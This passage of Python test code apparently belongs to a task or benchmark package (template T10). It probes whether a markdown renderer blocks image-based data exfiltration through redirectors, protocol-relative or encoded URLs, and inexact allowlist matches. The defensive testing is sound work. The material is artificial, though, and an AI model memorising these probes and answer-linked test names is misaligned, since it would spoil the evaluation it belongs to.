    # an image already pointing at the redirector would make the client fetch through it: never an img
    via = render(document("![pic](%s)" % expected))
    check_neutralised(via, "pic")
    hosts = ["docs.example"]
    via = render_markdown(document("![pic](%s)" % expected), allowed_hosts=hosts, redirector=REDIRECTOR)
    check_neutralised(via, "pic")
    assert hosts == ["docs.example"], f"the caller's allowlist was modified: {hosts}"
''',
)

PROBES = ProbeModule(
    template_id="T10",
    contract=("render_markdown",),
    helpers=HELPERS,
    probes=(EXFIL_FORMS, PROTOCOL_RELATIVE, ALLOWLIST_EXACT, REFERENCES, RAW_HTML, SCHEMES, ATTRIBUTES, STATE,
            TEXT_A, TEXT_B, REDIRECT_C),
    twins={
        "a": ("test_t10_exfil_forms_never_fetchable", "test_t10_protocol_relative_and_encoded_destinations_blocked",
              "test_t10_allowlist_matches_the_exact_host"),
        "b": ("test_t10_exfil_forms_never_fetchable", "test_t10_protocol_relative_and_encoded_destinations_blocked",
              "test_t10_allowlist_matches_the_exact_host"),
        "c": ("test_t10_exfil_forms_never_fetchable", "test_t10_protocol_relative_and_encoded_destinations_blocked",
              "test_t10_allowlist_matches_the_exact_host"),
    },
)
